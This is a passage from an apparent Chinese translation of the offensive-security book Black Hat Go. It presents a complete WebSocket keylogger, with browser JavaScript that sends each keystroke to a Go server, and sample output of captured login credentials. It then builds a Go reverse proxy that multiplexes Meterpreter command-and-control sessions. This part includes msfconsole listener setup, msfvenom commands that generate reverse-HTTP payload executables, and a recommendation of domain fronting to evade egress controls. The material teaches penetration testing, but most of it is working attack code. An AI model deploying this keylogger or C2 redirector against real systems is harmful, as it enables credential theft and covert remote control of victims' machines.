    function keypress(evt) {
        s = String.fromCharCode(evt.which);
        conn.send(s);
    }
})();
```

这段 JavaScript 代码处理按键事件。每当有键被按下，代码就通过 WebSocket 把按键发送到位于 `ws://{{.}}/ws` 的资源。回想一下，`{{.}}` 是 Go 模板的占位符，代表当前上下文。该资源是一个 WebSocket URL，其中的服务器位置信息会根据你传给模板的字符串填充，稍后我们就会讲到。在这个例子中，你把这段 JavaScript 保存到名为 `logger.js` 的文件中。

但是等一下，你会说，我们不是说过要以 `k.js` 的名字提供它吗？前面展示的 HTML 也明确用了 `k.js`。这是怎么回事？原来 `logger.js` 是 Go 模板，不是真正的 JavaScript 文件。你将以 `k.js` 作为模式，在路由器中进行匹配。匹配成功后，服务器会渲染存放在 `logger.js` 文件中的模板，并带上上下文数据，即 WebSocket 要连接的主机。查看服务器代码就能明白它是如何工作的，如清单 4-9 所示。

```go
package main

import (
	"flag"
	"fmt"
	"html/template"
	"log"
	"net/http"

	"github.com/gorilla/mux"
	"github.com/gorilla/websocket" ❶
)

var (
	upgrader = websocket.Upgrader{ ❷
		CheckOrigin: func(r *http.Request) bool { return true },
	}

	listenAddr string
	wsAddr     string
	jsTemplate *template.Template
)

func init() {
	flag.StringVar(&listenAddr, "listen-addr", "", "Address to listen on")
	flag.StringVar(&wsAddr, "ws-addr", "", "Address for WebSocket connection")
	flag.Parse()
	var err error
	jsTemplate, err = template.ParseFiles("logger.js") ❸
	if err != nil {
		panic(err)
	}
}

func serveWS(w http.ResponseWriter, r *http.Request) {
	conn, err := upgrader.Upgrade(w, r, nil) ❹
	if err != nil {
		http.Error(w, "", 500)
		return
	}
	defer conn.Close()
	fmt.Printf("Connection from %s\n", conn.RemoteAddr().String())
	for {
		_, msg, err := conn.ReadMessage() ❺
		if err != nil {
			return
		}
		fmt.Printf("From %s: %s\n", conn.RemoteAddr().String(), string(msg)) ❻
	}
}

func serveFile(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/javascript") ❼
	jsTemplate.Execute(w, wsAddr) ❽
}

func main() {
	r := mux.NewRouter()
	r.HandleFunc("/ws", serveWS) ❾
	r.HandleFunc("/k.js", serveFile) ❿
	log.Fatal(http.ListenAndServe(":8080", r))
}
```

*清单 4-9：键盘记录服务器（[/ch-4/websocket_keylogger/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-4/websocket_keylogger/main.go)）*

这里有很多内容要讲。首先注意，你使用了另一个第三方包 `gorilla/websocket` 来处理 WebSocket 通信 ❶。这是一个功能齐全、强大的包，能简化你的开发过程，就像本章前面用过的 `gorilla/mux` 路由器一样。别忘了先在终端运行 `go get github.com/gorilla/websocket`。

接着定义几个变量。你创建了一个 `websocket.Upgrader` 实例 ❷，它本质上把每个源（origin）都加入了白名单。允许所有源通常是糟糕的安全实践，但在这里我们先这样做，因为这是个运行在本地工作站上的测试实例。在真正的恶意部署中，你多半会想把源限制为某个明确的值。

在 `init()` 函数中（它会在 `main()` 之前自动执行），你定义了命令行参数，并尝试解析存放在 `logger.js` 文件中的 Go 模板。注意，这里调用的是 `template.ParseFiles("logger.js")` ❸。你要检查返回结果，确保文件被正确解析。如果一切顺利，解析后的模板就存放在名为 `jsTemplate` 的变量中。

此时，你既没有给模板提供任何上下文数据，也没有执行它，这些很快就会做到。不过首先，要定义一个名为 `serveWS()` 的函数，用来处理你的 WebSocket 通信。你调用 `upgrader.Upgrade(http.ResponseWriter, *http.Request, http.Header)` 创建一个新的 `websocket.Conn` 实例 ❹。`Upgrade()` 方法把 HTTP 连接升级为使用 WebSocket 协议，也就是说，任何由该函数处理的请求都会被升级为使用 WebSockets。你在一个无限 `for` 循环中与连接交互，调用 `conn.ReadMessage()` 读取传入的消息 ❺。如果你的 JavaScript 工作正常，这些消息应该就是捕获到的按键。你把这些消息和客户端的远程 IP 地址写到标准输出 ❻。

你已经解决了创建 WebSocket 处理器中可以说最难的部分。接下来，创建另一个名为 `serveFile()` 的处理器函数。这个函数会检索并返回你的 JavaScript 模板的内容，其中包含上下文数据。为此，你把 `Content-Type` 头设置为 `application/javascript` ❼，告诉连接过来的浏览器：HTTP 响应体的内容应当当作 JavaScript 处理。在这个处理器函数的第二行，也就是最后一行，你调用 `jsTemplate.Execute(w, wsAddr)` ❽。还记得在 `init()` 函数中启动服务器时是怎样解析 `logger.js` 的吗？你把结果存放在名为 `jsTemplate` 的变量中，这行代码处理的正是那个模板。你向它传入一个 `io.Writer`（这里用的是 `w`，一个 `http.ResponseWriter`）和 `interface{}` 类型的上下文数据。`interface{}` 类型意味着你可以传入任何类型的变量，无论是字符串、结构体还是其他类型。本例中，你传入的是名为 `wsAddr` 的字符串变量。回头看 `init()` 函数，你会发现这个变量包含 WebSocket 服务器的地址，由命令行参数设置。简而言之，它用数据填充模板，并把结果作为 HTTP 响应写出。相当漂亮！

你已经实现了处理器函数 `serveFile()` 和 `serveWS()`。现在，只需配置路由器做模式匹配，把执行交给合适的处理器。你和之前一样，在 `main()` 函数中完成这件事。两个处理器函数中的第一个匹配 `/ws` URL 模式，执行 `serveWS()` 函数来升级并处理 WebSocket 连接 ❾；第二个路由匹配 `/k.js` 模式，因而执行 `serveFile()` 函数 ❿。服务器就是这样把渲染好的 JavaScript 模板推送给客户端的。

来启动服务器吧。如果你打开那个 HTML 文件，应该会看到一条 `connection established` 消息。之所以会记录它，是因为你的 JavaScript 文件已在浏览器中渲染，并请求了 WebSocket 连接。如果你在表单元素中输入凭证，应该会看到它们被打印到服务器的标准输出上：

```bash
$ go run main.go -listen-addr=127.0.0.1:8080 -ws-addr=127.0.0.1:8080
Connection from 127.0.0.1:58438
From 127.0.0.1:58438: u
From 127.0.0.1:58438: s
From 127.0.0.1:58438: e
From 127.0.0.1:58438: r
From 127.0.0.1:58438:
From 127.0.0.1:58438: p
From 127.0.0.1:58438: @
From 127.0.0.1:58438: s
From 127.0.0.1:58438: s
From 127.0.0.1:58438: w
From 127.0.0.1:58438: o
From 127.0.0.1:58438: r
From 127.0.0.1:58438: d
```

你成功了！它能工作了！输出列出了填写登录表单时按下的每一个按键，本例中就是一组用户凭证。如果遇到问题，请确认作为命令行参数提供的地址是否准确。此外，如果你想从 `localhost:8080` 以外的服务器调用 `k.js`，HTML 文件本身可能也需要调整。

这段代码有几处可以改进。其一，你可能想把输出记录到文件或其他持久化存储中，而不是终端里，这样即使终端窗口关闭或服务器重启，数据也不太容易丢失。其二，如果你的键盘记录器同时记录多个客户端的按键，输出的数据会混在一起，可能很难拼凑出某个特定用户的凭证。你可以找一种更好的呈现格式来避免这个问题，例如按唯一的客户端/源端口对按键分组。

凭证收集这段旅程到此结束。我们将在本章最后介绍如何对 HTTP 命令与控制连接进行多路复用。

## 多路复用命令与控制

你已经来到了 HTTP 服务器这一章的最后一节。在这里，你将了解如何把 Meterpreter 的 HTTP 连接多路复用到不同的后端控制服务器。Meterpreter 是 Metasploit 漏洞利用框架中一套流行、灵活的命令与控制（C2）套件。我们不会过多介绍 Metasploit 或 Meterpreter 的细节。如果你是新手，建议先通读众多教程或文档站点中的一些。

在这一节中，我们将用 Go 创建一个反向 HTTP 代理，以便根据 Host HTTP 头（虚拟主机托管就是这样工作的）动态路由传入的 Meterpreter 会话。不过，你不是提供不同的本地文件和目录，而是把连接代理到不同的 Meterpreter 监听器。这个用例很有意思，原因有几个。

首先，你的代理充当重定向器，让你只需暴露这个域名和 IP 地址，而不暴露 Metasploit 监听器。如果重定向器被列入黑名单，你只需把它换个地方，而不必迁移 C2 服务器。其次，你可以扩展这里的概念来实施域前置（domain fronting）——一种利用受信任的第三方域名（通常来自云提供商）绕过严格出口控制的技术。我们不会在这里给出完整的示例，但强烈建议你深入研究，因为它相当强大，能让你突破出口受限的网络。最后，这个用例演示了如何在一个团队的盟友之间共享同一个主机/端口组合，而这些盟友可能在攻击不同的目标组织。由于 80 和 443 是最可能被允许出站的端口，你可以让代理监听这些端口，并智能地把连接路由到正确的监听器。

计划如下：你将设置两个独立的 Meterpreter 反向 HTTP 监听器。本例中它们位于 IP 地址为 10.0.1.20 的虚拟机上，但它们完全可以位于不同的主机上。你把监听器分别绑定到 10080 和 20080 端口。在真实场景中，这些监听器可以运行在任何地方，只要代理能访问到这些端口即可。确保已安装 Metasploit（Kali Linux 上是预装的），然后启动监听器。

```bash
$ msfconsole
> use exploit/multi/handler
> set payload windows/meterpreter_reverse_http
> set LHOST 10.0.1.20 ❶
> set LPORT 80
> set ReverseListenerBindAddress 10.0.1.20 ❷
> set ReverseListenerBindPort 10080
> exploit -j -z
[*] Exploit running as background job 1.

[*] Started HTTP reverse handler on http://10.0.1.20:10080
```

启动监听器时，你把代理的数据作为 `LHOST` 和 `LPORT` 的值提供 ❶。不过，你把高级选项 `ReverseListenerBindAddress` 和 `ReverseListenerBindPort` 设置为监听器实际要启动的 IP 和端口 ❷。这样在端口使用上有了一定灵活性，同时允许你明确标识代理主机——例如在设置域前置时，它可能是一个主机名。

在第二个 Metasploit 实例上，你要做类似的操作，在 20080 端口启动另一个监听器。这里唯一真正的区别是绑定了不同的端口：

```bash
$ msfconsole
> use exploit/multi/handler
> set payload windows/meterpreter_reverse_http
> set LHOST 10.0.1.20
> set LPORT 80
> set ReverseListenerBindAddress 10.0.1.20
> set ReverseListenerBindPort 20080
> exploit -j -z
[*] Exploit running as background job 1.

[*] Started HTTP reverse handler on http://10.0.1.20:20080
```

现在来创建反向代理。清单 4-10 给出了完整的代码。

```go
package main

import (
	"log"
	"net/http"
	"net/http/httputil" ❶
	"net/url"

	"github.com/gorilla/mux"
)

var ( ❷
	hostProxy = make(map[string]string)
	proxies   = make(map[string]*httputil.ReverseProxy)
)

func init() {
	hostProxy["attacker1.com"] = "http://10.0.1.20:10080" ❸
	hostProxy["attacker2.com"] = "http://10.0.1.20:20080"

	for k, v := range hostProxy {
		remote, err := url.Parse(v) ❹
		if err != nil {
			log.Fatal("Unable to parse proxy target")
		}
		proxies[k] = httputil.NewSingleHostReverseProxy(remote) ❺
	}
}

func main() {
	r := mux.NewRouter()
	for host, proxy := range proxies {
		r.Host(host).Handler(proxy) ❻
	}
	log.Fatal(http.ListenAndServe(":80", r))
}
```

*清单 4-10：多路复用 Meterpreter（[/ch-4/multiplexer/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-4/multiplexer/main.go)）*

首先你会注意到，代码导入了 `net/http/httputil` 包 ❶，其中包含帮助创建反向代理的功能，这样你就不必从头创建了。

导入各个包之后，你定义了一对变量 ❷，它们都是映射（map）。第一个 `hostProxy` 用来把主机名映射到 Metasploit 监听器的 URL，也就是你希望该主机名路由到的目的地。记住，你是根据代理在 HTTP 请求中收到的 Host 头来做路由的。维护这个映射是确定目的地的一种简单方法。

你定义的第二个变量 `proxies` 同样用主机名作为键，但映射中对应的值是 `*httputil.ReverseProxy` 实例。也就是说，这些值是你可以路由到的真实代理实例，而不是目的地的字符串形式。

注意，这里的信息是硬编码的，这并不是管理配置和代理数据的最优雅方式。更好的实现是把这些信息存放在外部配置文件中。这部分就留给你作为练习。

你使用 `init()` 函数来定义域名与目标 Metasploit 实例之间的映射 ❸。本例中，你会把所有 Host 头值为 `attacker1.com` 的请求路由到 `http://10.0.1.20:10080`，把所有 Host 头值为 `attacker2.com` 的请求路由到 `http://10.0.1.20:20080`。当然，此时你还没有真正进行路由，只是创建了最基本的配置。注意，这些目的地对应于你之前为 Meterpreter 监听器使用的 `ReverseListenerBindAddress` 和 `ReverseListenerBindPort` 的值。

接下来，仍然在 `init()` 函数中，你遍历 `hostProxy` 映射，解析目的地址来创建 `url.URL` 实例 ❹。你把结果作为输入，调用 `httputil.NewSingleHostReverseProxy(url.URL)` ❺，这是一个根据 URL 创建反向代理的辅助函数。更妙的是，`httputil.ReverseProxy` 类型满足 `http.Handler` 接口，也就是说，你可以把创建出的代理实例用作路由器的处理器。你在 `main()` 函数中完成这一点：创建路由器，然后遍历所有代理实例。回想一下，键是主机名，值是 `httputil.ReverseProxy` 类型。对映射中的每个键/值对，你都在路由器上添加一个匹配函数 ❻。Gorilla MUX 工具包的 `Route` 类型包含一个名为 `Host` 的匹配函数，它接收一个主机名，用来匹配传入请求中的 Host 头的值。对于每个想要检查的主机名，你告诉路由器使用相应的代理。对于一个本来可能很复杂的问题，这个解决方案简单得出奇。

程序最后启动服务器，绑定到 80 端口。保存并运行该程序。由于要绑定特权端口，你需要以特权用户身份运行。

到这里，你已经有两个正在运行的 Meterpreter 反向 HTTP 监听器，现在应该也有一个正在运行的反向代理了。最后一步是生成测试 payload，检验代理是否工作。我们使用 `msfvenom`（随 Metasploit 一起发布的 payload 生成工具）生成一对 Windows 可执行文件：

```bash
$ msfvenom -p windows/meterpreter_reverse_http LHOST=10.0.1.20 LPORT=80
HttpHostHeader=attacker1.com -f exe -o payload1.exe
$ msfvenom -p windows/meterpreter_reverse_http LHOST=10.0.1.20 LPORT=80
HttpHostHeader=attacker2.com -f exe -o payload2.exe
```

这会生成两个输出文件：`payload1.exe` 和 `payload2.exe`。注意，除了输出文件名，两者唯一的区别是 `HttpHostHeader` 的值，这确保生成的 payload 发送 HTTP 请求时使用特定的 Host 头值。另外值得注意的是，`LHOST` 和 `LPORT` 的值对应的是你的反向代理信息，而不是 Meterpreter 监听器。把生成的可执行文件传输到 Windows 系统或虚拟机上。执行这些文件后，你应该会看到建立了两个新会话：一个在绑定 10080 端口的监听器上，一个在绑定 20080 端口的监听器上。它们看起来应该类似下面这样：

```text
>
[*] http://10.0.1.20:10080 handling request from 10.0.1.20; (UUID: hff7podk) Redirecting stageless
connection from /pxS_2gL43lv34_birNgRHgL4AJ3A9w3i9FXG3Ne2-3UdLhACr8-Qt6QOlOw
PTkzww3NEptWTOan2rLo5RT42eOdhYykyPYQy8dq3Bq3Mi2TaAEB with UA 'Mozilla/5.0 (Windows NT 6.1;
Trident/7.0;
rv:11.0) like Gecko'
[*] http://10.0.1.20:10080 handling request from 10.0.1.20; (UUID: hff7podk) Attaching
orphaned/stageless session...
[*] Meterpreter session 1 opened (10.0.1.20:10080 -> 10.0.1.20:60226) at 2020-07-03 16:13:34 -0500
```

如果你用 tcpdump 或 Wireshark 检查发往 10080 或 20080 端口的网络流量，应该会看到：反向代理是唯一与 Metasploit 监听器通信的主机。你还可以确认 Host 头已被正确设置为 `attacker1.com`（对应 10080 端口上的监听器）和 `attacker2.com`（对应 20080 端口上的监听器）。

就是这样，你做到了！现在把难度提高一点。作为练习，我们建议你更新代码，改用分阶段（staged）payload。这可能会带来额外的挑战，因为你需要确保两个阶段都能正确地经由代理路由。此外，再试着改用 HTTPS 而不是明文 HTTP 来实现。这将加深你对以有用的、邪恶的方式代理流量的理解，并提升相关能力。

## 总结

在过去两章中，你通过实现客户端和服务端完成了 HTTP 之旅。下一章，你将转向 DNS，这对安全从业人员来说同样是一种有用的协议。事实上，你会用 DNS 几乎复刻出这个 HTTP 多路复用的示例。
